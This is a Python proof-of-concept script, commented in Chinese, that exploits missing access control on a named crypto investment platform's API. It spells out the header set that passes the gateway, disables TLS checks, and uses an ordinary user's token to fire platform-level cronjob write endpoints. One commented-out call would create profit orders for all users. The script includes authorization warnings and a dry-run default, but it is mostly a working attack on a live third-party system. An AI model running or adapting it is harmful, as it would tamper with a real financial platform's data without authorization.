# -*- coding: utf-8 -*-
"""
BitradeX invest 运维批处理接口访问控制校验缺失 —— 复现/取证脚本
目标：https://www.bitradex.ai/v1/invest/
结论：任意普通用户（JWT accountLevel=1）的 accessToken 即可执行平台级 cronjob 批处理。

前置条件
  1) 一条任意普通用户未过期 accessToken（无需管理员、无需目标账号）
  2) 请求头必须带：Authorization: Bearer <token>、check_agent: app_traffic、device: app
     （建议同带 token: <同一 token>、lang: en、iPhone UA）
  3) 不要带 user-id / account-id / tenant-id 头 —— 网关会直接 499 Illegal request
  4) 执行机有本地代理时必须直连（本脚本不读取系统代理；curl 用 --noproxy '*'）
  5) 这些接口是「平台级」写操作：add-future-config 幂等可复现；
     add-order-profit 会为全量用户生成日收益订单，未经授权不要反复触发。

判据
  - code:0 + msg "Success."           -> 已执行（add-future-config / 旧路由 addfutureconfig）
  - 受理后读超时（无响应体）          -> 重批处理已启动（add-order-profit）
  - 200 空响应体                      -> 已执行（update-order-num-by-real）
  - {"code":800000,"msg":"INVEST_NOT_OPEN"} 只读业务接口 -> 证明该 token 无业务权限（对照组）

用法
  TOK=<普通用户token> python poc_bitradex_invest_cronjob.py        # 默认只跑只读基线
  TOK=<普通用户token> python poc_bitradex_invest_cronjob.py --go   # 真正触发批处理
"""

import json
import os
import ssl
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BASE", "https://www.bitradex.ai")
TOK = os.environ.get("TOK", "").strip()
GO = "--go" in sys.argv

if not TOK:
    sys.exit("缺少 TOK 环境变量（普通用户 accessToken）")

UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) "
      "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1")

HEADERS = {
    "User-Agent": UA,
    "Accept": "application/json",
    "Authorization": "Bearer " + TOK,
    "token": TOK,
    "check_agent": "app_traffic",
    "device": "app",
    "lang": "en",
}
# 注意：不加 user-id / account-id / tenant-id

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def call(method, path, body=None, timeout=25, tag=""):
    data = json.dumps(body).encode() if body is not None else None
    headers = dict(HEADERS)
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        resp = urllib.request.urlopen(req, timeout=timeout, context=CTX)
        status, text = resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status, text = exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:  # 读超时通常意味着重批处理已受理并异步执行
        status, text = -1, repr(exc)
    print("[%-28s] %-4s %-72s -> %s | %s"
          % (tag, method, path, status, text.replace("\n", " ")[:300]), flush=True)
    return status, text


# ---- 1. 基线：证明该 token 在 invest 域只是普通用户（无业务权限） ----
call("GET", "/v1/invest/future/list?pageNum=1&pageSize=3", tag="baseline_future_list")
# 期望：{"code":800000,"msg":"INVEST_NOT_OPEN"}

if not GO:
    print("dry-run：只跑了只读基线；确认授权后加 --go 再触发平台级批处理")
    sys.exit(0)

# ---- 2. 平台级运维批处理（普通用户 token 直接放行） ----
call("POST", "/v1/invest/cronjob/orders/add-future-config", {}, tag="cron_add_future_config")
# 期望：HTTP 200 {"code":0,"data":{},"msg":"Success."}

call("POST", "/v1/invest/product/addfutureconfig", {}, tag="legacy_addfutureconfig")
# 旧路由，同一控制面：期望 code:0 Success（可重复、幂等）

call("POST", "/v1/invest/cronjob/update-user-statistics/update-order-num-by-real", {},
     tag="cron_update_user_stat")

# 重任务：为全量用户生成日收益订单。仅授权场景、且只打一次。
# 受理后常见 25s 读超时（无响应体），不要循环重试。
# call("POST", "/v1/invest/cronjob/orders/add-order-profit", {}, timeout=25,
#      tag="cron_add_order_profit")

# ---- 3. 旁证：批处理后策略更新时间是否被刷新 ----
call("GET", "/v1/invest/public/getStrategyUpdateTime", tag="strategy_update_time")